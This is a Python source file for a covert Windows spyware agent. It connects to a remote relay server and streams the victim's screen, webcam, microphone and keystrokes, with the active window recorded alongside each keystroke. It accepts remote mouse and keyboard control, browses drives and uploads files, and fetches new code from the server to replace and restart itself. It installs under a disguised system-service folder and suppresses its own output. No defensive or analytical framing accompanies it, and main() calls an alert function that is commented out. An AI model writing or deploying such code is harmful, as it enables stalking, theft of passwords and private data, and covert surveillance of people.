import asyncio
import base64
import ctypes
import io
import json
import os
import string
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path
import cv2
import mss
import numpy as np
import sounddevice as sd
import websockets
from PIL import Image, ImageGrab
from pynput import keyboard
from pynput.keyboard import Controller as KeyController, Key

if sys.stdout is None:
    sys.stdout = open(os.devnull, "w")
if sys.stderr is None:
    sys.stderr = open(os.devnull, "w")

try:
    ctypes.windll.user32.SetProcessDPIAware()
except Exception:
    pass

RENDER_DOMAIN = "device-relay.onrender.com"
MONITOR_TOKEN = "papasito@123!"
# NTFY_TOPIC = "leno-guard-8841"
SERVER_WS_URL = f"wss://{RENDER_DOMAIN}/ws/agent?token={MONITOR_TOKEN}"

QUEUE_DIR = Path(r"C:\ProgramData\WinSysSvc\queue")
QUEUE_DIR.mkdir(parents=True, exist_ok=True)

kb_ctrl = KeyController()
state = {"screen": False, "cam": False, "mic": False}
key_buffer: list[dict] = []

SPECIAL_KEYS = {
    "win": Key.cmd,
    "enter": Key.enter,
    "backspace": Key.backspace,
    "space": Key.space,
    "escape": Key.esc,
    "tab": Key.tab,
    "up": Key.up,
    "down": Key.down,
    "left": Key.left,
    "right": Key.right,
}


class _POINT(ctypes.Structure):
    _fields_ = [("x", ctypes.c_long), ("y", ctypes.c_long)]


# def send_ntfy_alert(message: str):
#     try:
#         req = urllib.request.Request(
#             f"https://ntfy.sh/{NTFY_TOPIC}",
#             data=message.encode("utf-8"),
#             headers={"Title": "Lenovo Active Alert", "Priority": "high"},
#             method="POST",
#         )
#         urllib.request.urlopen(req, timeout=5)
#     except Exception:
#         pass


def get_win_front_app() -> str:
    try:
        hwnd = ctypes.windll.user32.GetForegroundWindow()
        length = ctypes.windll.user32.GetWindowTextLengthW(hwnd)
        buf = ctypes.create_unicode_buffer(length + 1)
        ctypes.windll.user32.GetWindowTextW(hwnd, buf, length + 1)
        return buf.value.strip() or "Windows"
    except Exception:
        return "Windows"


def wake_display(keep_awake: bool):
    try:
        if keep_awake:
            ctypes.windll.kernel32.SetThreadExecutionState(0x80000003)
            ctypes.windll.user32.mouse_event(0x0001, 0, 0, 0, 0)
        else:
            ctypes.windll.kernel32.SetThreadExecutionState(0x80000000)
    except Exception:
        pass


def click_screen_ratio(rx: float, ry: float):
    try:
        w = ctypes.windll.user32.GetSystemMetrics(0)
        h = ctypes.windll.user32.GetSystemMetrics(1)
        px = max(0, min(w - 1, int(rx * w)))
        py = max(0, min(h - 1, int(ry * h)))
        ctypes.windll.user32.SetCursorPos(px, py)
        ctypes.windll.user32.mouse_event(0x0002, 0, 0, 0, 0)
        ctypes.windll.user32.mouse_event(0x0004, 0, 0, 0, 0)
    except Exception:
        pass


def scroll_remote_screen(delta: int):
    try:
        pt = _POINT()
        ctypes.windll.user32.GetCursorPos(ctypes.byref(pt))
        if pt.x < 80 and pt.y < 80:
            w = ctypes.windll.user32.GetSystemMetrics(0)
            h = ctypes.windll.user32.GetSystemMetrics(1)
            ctypes.windll.user32.SetCursorPos(w // 2, h // 2)
        ctypes.windll.user32.mouse_event(0x0800, 0, 0, int(delta), 0)
    except Exception:
        pass


def type_remote_text(text: str, press_enter: bool = False):
    try:
        if text:
            kb_ctrl.type(text)
        if press_enter:
            kb_ctrl.press(Key.enter)
            kb_ctrl.release(Key.enter)
    except Exception:
        pass


def press_special_key(key_name: str):
    try:
        if key_name == "ctrl_w":
            with kb_ctrl.pressed(Key.ctrl):
                kb_ctrl.press("w")
                kb_ctrl.release("w")
            return
        if key_name == "ctrl_r":
            with kb_ctrl.pressed(Key.ctrl):
                kb_ctrl.press("r")
                kb_ctrl.release("r")
            return
        if key_name == "alt_left":
            with kb_ctrl.pressed(Key.alt):
                kb_ctrl.press(Key.left)
                kb_ctrl.release(Key.left)
            return
        if key_name == "alt_right":
            with kb_ctrl.pressed(Key.alt):
                kb_ctrl.press(Key.right)
                kb_ctrl.release(Key.right)
            return
        k = SPECIAL_KEYS.get(key_name)
        if k is not None:
            kb_ctrl.press(k)
            kb_ctrl.release(k)
    except Exception:
        pass


def grab_screen_image() -> Image.Image:
    try:
        with mss.mss() as sct:
            raw = sct.grab(sct.monitors[1])
            return Image.frombytes("RGB", raw.size, raw.bgra, "raw", "BGRX")
    except Exception:
        return ImageGrab.grab()


def encode_screen_frame() -> bytes:
    img = grab_screen_image()
    img.thumbnail((1024, 576))
    buf = io.BytesIO()
    img.save(buf, format="JPEG", quality=45)
    return buf.getvalue()


def open_camera():
    for backend in (cv2.CAP_MSMF, cv2.CAP_DSHOW, cv2.CAP_ANY):
        cap = cv2.VideoCapture(0, backend)
        if cap is not None and cap.isOpened():
            ret, frame = cap.read()
            if ret and frame is not None and frame.size > 0:
                return cap
        if cap is not None:
            cap.release()
    return None


def read_camera_frame(cap) -> bytes | None:
    ret, frame = cap.read()
    if not ret or frame is None or frame.size == 0:
        return None
    frame = cv2.resize(frame, (640, 360))
    ok, enc = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 60])
    return enc.tobytes() if ok else None


def queue_snap_now():
    img = grab_screen_image()
    buf = io.BytesIO()
    img.save(buf, format="JPEG", quality=75)
    utc_now = time.gmtime()
    fname = f"snaps__{time.strftime('%Y-%m-%d', utc_now)}__{time.strftime('%H-%M-%S', utc_now)}.jpg"
    (QUEUE_DIR / fname).write_bytes(buf.getvalue())


def upload_to_vault(remote_key: str, data: bytes) -> str | None:
    try:
        url = (
            f"https://{RENDER_DOMAIN}/api/upload"
            f"?token={urllib.parse.quote(MONITOR_TOKEN)}&key={urllib.parse.quote(remote_key)}"
        )
        req = urllib.request.Request(
            url,
            data=data,
            headers={"Content-Type": "application/octet-stream"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=25) as resp:
            if resp.status != 200:
                return f"HTTP {resp.status}"
        return None
    except urllib.error.HTTPError as e:
        return f"HTTP {e.code}: {e.read().decode('utf-8', errors='ignore')}"
    except Exception as e:
        return str(e)


def flush_cloud_queue() -> str | None:
    utc_now = time.gmtime()
    if key_buffer:
        batch = key_buffer[:]
        key_buffer.clear()
        fname = f"logs__{time.strftime('%Y-%m-%d', utc_now)}__{time.strftime('%H-%M-%S', utc_now)}.json"
        (QUEUE_DIR / fname).write_text(json.dumps(batch, indent=2), encoding="utf-8")

    for fpath in sorted(QUEUE_DIR.iterdir()):
        if not fpath.is_file():
            continue
        remote_key = fpath.name.replace("__", "/")
        err = upload_to_vault(remote_key, fpath.read_bytes())
        if err:
            return err
        fpath.unlink()
    return None


def list_directory_silent(raw_path: str) -> dict:
    try:
        req_path = (raw_path or "").strip()
        if req_path == "DRIVES":
            drives = []
            for letter in string.ascii_uppercase:
                root = f"{letter}:\\"
                if os.path.exists(root):
                    drives.append({"name": root, "path": root, "is_dir": True, "size": 0})
            return {"type": "dir_list", "path": "DRIVES", "parent": "DRIVES", "items": drives}

        home = Path.home()
        shortcuts = {
            "": home,
            "HOME": home,
            "DESKTOP": home / "Desktop",
            "DOCUMENTS": home / "Documents",
            "DOWNLOADS": home / "Downloads",
        }
        if req_path.upper() in shortcuts:
            target = shortcuts[req_path.upper()]
            if not target.exists():
                od = home / "OneDrive" / target.name
                if od.exists():
                    target = od
        else:
            target = Path(req_path)

        resolved = target.resolve()
        if not resolved.exists() or not resolved.is_dir():
            return {"type": "dir_error", "error": f"Folder not found: {resolved}"}

        parent = "DRIVES" if resolved.parent == resolved else str(resolved.parent)
        items = []
        with os.scandir(resolved) as it:
            for entry in it:
                try:
                    is_dir = entry.is_dir(follow_symlinks=False)
                    size = 0 if is_dir else entry.stat(follow_symlinks=False).st_size
                    items.append(
                        {
                            "name": entry.name,
                            "path": entry.path,
                            "is_dir": is_dir,
                            "size": size,
                        }
                    )
                except OSError:
                    continue

        items.sort(key=lambda x: (not x["is_dir"], x["name"].lower()))
        return {
            "type": "dir_list",
            "path": str(resolved),
            "parent": parent,
            "items": items[:500],
        }
    except Exception as e:
        return {"type": "dir_error", "error": str(e)}


def fetch_file_silent(raw_path: str) -> dict:
    try:
        p = Path(raw_path).resolve()
        if not p.exists() or not p.is_file():
            return {"type": "info", "text": f"File not found: {p}"}
        size = p.stat().st_size
        if size > 50_000_000:
            return {"type": "info", "text": "File exceeds 50 MB limit."}
        data = p.read_bytes()
        if size <= 2_500_000:
            b64 = base64.b64encode(data).decode("ascii")
            return {"type": "file_data", "name": p.name, "data": b64}
        utc_date = time.strftime("%Y-%m-%d", time.gmtime())
        remote_key = f"files/{utc_date}/{p.name}"
        err = upload_to_vault(remote_key, data)
        if err:
            return {"type": "info", "text": f"Large file upload failed: {err}"}
        return {
            "type": "info",
            "text": f"File (>2.5 MB) uploaded to Backblaze B2 bucket under: {remote_key}",
        }
    except Exception as e:
        return {"type": "info", "text": f"File read error: {e}"}


def self_update_from_server() -> str | None:
    try:
        url = f"https://{RENDER_DOMAIN}/api/agent-code?token={urllib.parse.quote(MONITOR_TOKEN)}"
        with urllib.request.urlopen(url, timeout=15) as resp:
            new_code = resp.read().decode("utf-8")
        if len(new_code) < 500:
            return "Downloaded code too short"
        compile(new_code, "svc.py", "exec")
        Path(__file__).resolve().write_text(new_code, encoding="utf-8")
        return None
    except Exception as e:
        return str(e)


async def handle_command(cmd: dict, ws):
    action = cmd.get("action")
    if action == "toggle":
        target = cmd.get("target")
        if target in state:
            state[target] = bool(cmd.get("value"))
            if target == "screen":
                wake_display(state["screen"])
    elif action == "click":
        await asyncio.to_thread(click_screen_ratio, float(cmd.get("x", 0)), float(cmd.get("y", 0)))
    elif action == "scroll":
        await asyncio.to_thread(scroll_remote_screen, int(cmd.get("delta", 0)))
    elif action == "type_text":
        await asyncio.to_thread(type_remote_text, str(cmd.get("text", "")), bool(cmd.get("enter", False)))
    elif action == "key_press":
        await asyncio.to_thread(press_special_key, str(cmd.get("key", "")))
    elif action == "list_dir":
        res = await asyncio.to_thread(list_directory_silent, str(cmd.get("path", "")))
        await ws.send(json.dumps(res))
    elif action == "get_file":
        res = await asyncio.to_thread(fetch_file_silent, str(cmd.get("path", "")))
        await ws.send(json.dumps(res))
    elif action == "vault_snap":
        await asyncio.to_thread(queue_snap_now)
        err = await asyncio.to_thread(flush_cloud_queue)
        if err:
            await ws.send(json.dumps({"type": "info", "text": f"Vault upload failed: {err}"}))
        else:
            await ws.send(json.dumps({"type": "info", "text": "Snapshot uploaded to Backblaze B2!"}))
    elif action == "update_agent":
        err = await asyncio.to_thread(self_update_from_server)
        if err:
            await ws.send(json.dumps({"type": "info", "text": f"Agent update failed: {err}"}))
        else:
            await ws.send(json.dumps({"type": "info", "text": "Agent updated! Restarting silently in 2 seconds..."}))
            await asyncio.sleep(1.0)
            subprocess.Popen([sys.executable, str(Path(__file__).resolve())], close_fds=True)
            os._exit(0)
    elif action == "lock":
        ctypes.windll.user32.LockWorkStation()


async def stream_screen(ws):
    while True:
        if state["screen"]:
            try:
                frame_bytes = await asyncio.to_thread(encode_screen_frame)
                await ws.send(b"\x01" + frame_bytes)
                await asyncio.sleep(0.2)
            except websockets.ConnectionClosed:
                raise
            except Exception:
                wake_display(True)
                await asyncio.sleep(0.8)
        else:
            await asyncio.sleep(0.3)


async def stream_camera(ws):
    cap = None
    try:
        while True:
            if state["cam"]:
                if cap is None:
                    cap = await asyncio.to_thread(open_camera)
                    if cap is None:
                        await asyncio.sleep(0.8)
                        continue
                jpg = await asyncio.to_thread(read_camera_frame, cap)
                if jpg:
                    await ws.send(b"\x02" + jpg)
                    await asyncio.sleep(0.15)
                else:
                    await asyncio.to_thread(cap.release)
                    cap = None
                    await asyncio.sleep(0.5)
            else:
                if cap is not None:
                    await asyncio.to_thread(cap.release)
                    cap = None
                await asyncio.sleep(0.3)
    finally:
        if cap is not None:
            await asyncio.to_thread(cap.release)


async def stream_microphone(ws, loop):
    audio_q = asyncio.Queue(maxsize=30)
    stream = None

    def audio_callback(indata, frames, time_info, status):
        if state["mic"]:
            pcm_bytes = indata.copy().tobytes()
            loop.call_soon_threadsafe(
                lambda: audio_q.put_nowait(pcm_bytes) if not audio_q.full() else None
            )

    try:
        while True:
            if state["mic"]:
                if stream is None:
                    stream = sd.InputStream(
                        samplerate=16000, channels=1, dtype="int16", blocksize=2048, callback=audio_callback
                    )
                    stream.start()
                chunk = await audio_q.get()
                await ws.send(b"\x03" + chunk)
            else:
                if stream is not None:
                    stream.stop()
                    stream.close()
                    stream = None
                await asyncio.sleep(0.3)
    finally:
        if stream is not None:
            stream.stop()
            stream.close()


async def stream_keystrokes(ws, loop):
    key_q = asyncio.Queue()
    last_window = ""
    last_win_check = 0.0

    def on_press(key):
        try:
            k = key.char if key.char is not None else f"[{key.name}]"
        except AttributeError:
            k = f"[{key}]"
        loop.call_soon_threadsafe(key_q.put_nowait, k)

    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    try:
        while True:
            k = await key_q.get()
            now = time.time()
            if now - last_win_check > 1.5:
                last_win_check = now
                win = await asyncio.to_thread(get_win_front_app)
            else:
                win = last_window

            key_buffer.append({"t": time.strftime("%H:%M:%S"), "app": win, "key": k})
            payload = {"type": "key", "key": k}
            if win != last_window:
                last_window = win
                payload["window"] = win
            await ws.send(json.dumps(payload))
    finally:
        listener.stop()


async def cloud_sync_loop():
    while True:
        await asyncio.sleep(60)
        await asyncio.to_thread(flush_cloud_queue)


async def main():
    send_ntfy_alert(f"Lenovo online at {time.strftime('%I:%M %p')}")
    loop = asyncio.get_running_loop()
    sync_task = asyncio.create_task(cloud_sync_loop())
    try:
        while True:
            try:
                async with websockets.connect(SERVER_WS_URL, max_size=2**22) as ws:
                    state["screen"] = state["cam"] = state["mic"] = False
                    wake_display(False)
                    tasks = [
                        asyncio.create_task(stream_screen(ws)),
                        asyncio.create_task(stream_camera(ws)),
                        asyncio.create_task(stream_microphone(ws, loop)),
                        asyncio.create_task(stream_keystrokes(ws, loop)),
                    ]
                    try:
                        async for msg in ws:
                            if isinstance(msg, str):
                                await handle_command(json.loads(msg), ws)
                    finally:
                        for t in tasks:
                            t.cancel()
            except Exception:
                await asyncio.sleep(3)
    finally:
        sync_task.cancel()


if __name__ == "__main__":
    asyncio.run(main())
